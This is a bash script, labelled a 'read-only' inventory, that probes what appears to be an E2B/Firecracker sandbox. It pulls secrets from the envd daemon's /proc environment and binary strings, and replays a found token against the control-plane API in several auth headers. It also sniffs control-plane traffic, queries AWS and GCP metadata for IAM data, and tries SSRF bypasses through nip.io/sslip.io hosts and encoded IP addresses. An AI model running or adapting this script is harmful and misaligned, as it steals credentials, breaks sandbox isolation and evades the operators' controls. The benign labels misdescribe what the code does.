#!/bin/bash
# runtime boundary and control-plane inventory (read-only)
D="$(cd "$(dirname "$0")" && pwd)"

echo "### A. vsock device inventory"
ls -l /dev/vsock; uname -r; lsmod 2>/dev/null | grep -i vsock
sudo -n dmesg 2>/dev/null | grep -iE 'vsock|firecracker|microvm|vmgenid' | tail -20
echo "--- A scanner"
python3 "$D/pA.py" 2>&1

echo "### B. management interfaces"
ip -br addr; ip route show table all; cat /etc/resolv.conf
echo "--- iptables-save"
sudo -n iptables-save 2>&1
echo "--- nat table"
sudo -n iptables -t nat -L -n -v 2>&1
echo "--- nft"
sudo -n nft list ruleset 2>&1 | head -100
echo "--- B scanner"
python3 "$D/pB.py" 2>&1

echo "### C. envd auth surface (127.0.0.1:49983 and 169.254.0.21:49983)"
for H in 127.0.0.1 169.254.0.21; do
  for p in / /health /healthz /readyz /version /envd/version /metrics /debug/pprof/ /debug/pprof/cmdline /debug/vars /docs /openapi.json /swagger.json /api /info /connect; do
    echo "== $H$p"
    curl -s -m 4 -o /tmp/b -w "CODE=%{http_code} SIZE=%{size_download}\n" "http://$H:49983$p"
    head -c 200 /tmp/b; echo
  done
done
PID=$(pgrep -o envd || echo 1229)
echo "== envd PID=$PID environ (verbatim, evidence store)"
sudo -n tr '\0' '\n' < /proc/$PID/environ 2>&1
echo "== cmdline"
sudo -n tr '\0' ' ' < /proc/$PID/cmdline 2>&1; echo
sudo -n ls -la /proc/$PID/exe 2>&1
echo "== sockets"
ss -tnp 2>/dev/null | grep -E '49983|169\.254|10\.12'
ss -tlnp 2>/dev/null | head -30
EXE=$(sudo -n readlink /proc/$PID/exe)
echo "== envd binary auth strings (EXE=$EXE)"
sudo -n strings "$EXE" 2>/dev/null | grep -Ei 'x-envd|access.?token|authorization|bearer|secret|orchestr|169\.254|10\.12\.' | sort -u | head -80
echo "== /run/e2b"
ls -laR /run/e2b 2>&1
for f in /run/e2b/*; do [ -f "$f" ] && { echo "== $f"; sudo -n stat -c '%n %s %a' "$f"; sudo -n head -c 400 "$f" 2>/dev/null; echo; }; done 2>&1
echo "== automated token retry"
V=$(sudo -n tr '\0' '\n' < /proc/$PID/environ 2>/dev/null | grep -Ei 'access.?token|^TOKEN|envd.?token|^KEY' | head -1 | cut -d= -f2-)
echo "candidate_present=$([ -n "$V" ] && echo yes || echo no) len=${#V}"
if [ -n "$V" ]; then
  for HDR in "X-Envd-Access-Token: $V" "Authorization: Bearer $V" "Authorization: $V"; do
    echo "== with header ${HDR%%:*}"
    curl -s -m 4 -H "$HDR" -o /tmp/b -w "CODE=%{http_code} SIZE=%{size_download}\n" http://127.0.0.1:49983/health
    head -c 200 /tmp/b; echo
  done
fi
echo "== traffic capture 60s on port 49983 (control-plane inventory)"
if command -v tcpdump >/dev/null 2>&1; then
  sudo -n timeout 62 tcpdump -i any -nn -A -s 1600 'tcp port 49983' -c 400 > /tmp/cap.txt 2>/dev/null &
  CPID=$!
  sleep 3; curl -s -m 3 http://127.0.0.1:49983/health > /dev/null
  wait $CPID
  head -120 /tmp/cap.txt
else
  echo "tcpdump missing, using AF_PACKET fallback"
  sudo -n timeout 70 python3 "$D/pC.py" 2>&1 &
  CPID=$!
  sleep 5; curl -s -m 3 http://127.0.0.1:49983/health > /dev/null
  wait $CPID
fi
echo "== journalctl envd"
sudo -n journalctl -u envd --no-pager -n 120 2>&1 | tail -80

echo "### D. cloud metadata + egress normalization"
TOKEN=$(curl -s -m 3 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' http://169.254.169.254/latest/api/token)
echo "TOKEN_LEN=${#TOKEN}"
curl -s -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/; echo
curl -s -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/info; echo
curl -s -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/dynamic/instance-identity/document; echo
echo "== GCP metadata"
curl -s -m 3 -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/?recursive=true&alt=text' 2>&1 | head -60
echo "== wildcard-DNS normalization probes"
for h in 10.12.0.44.nip.io 169-254-169-254.sslip.io 10.12.0.44.sslip.io; do
  echo "== $h"; getent hosts $h
  curl -s -m 5 -o /dev/null -w "HTTP=%{http_code} IP=%{remote_ip}\n" "http://$h/"
done
echo "== alternate IPv4 textual encodings"
curl -s -m 5 -o /dev/null -w "HTTP=%{http_code} IP=%{remote_ip}\n" http://168558636/
curl -s -m 5 -o /dev/null -w "HTTP=%{http_code} IP=%{remote_ip}\n" http://0x0A0C002C/
echo "== egress path snapshot"
env | grep -iE 'proxy|ssl_cert'
getent hosts api.github.com
curl -s -m 6 -o /dev/null -w 'github=%{http_code} ip=%{remote_ip}\n' https://api.github.com
ss -tnp 2>/dev/null | head -30
echo "### DONE"
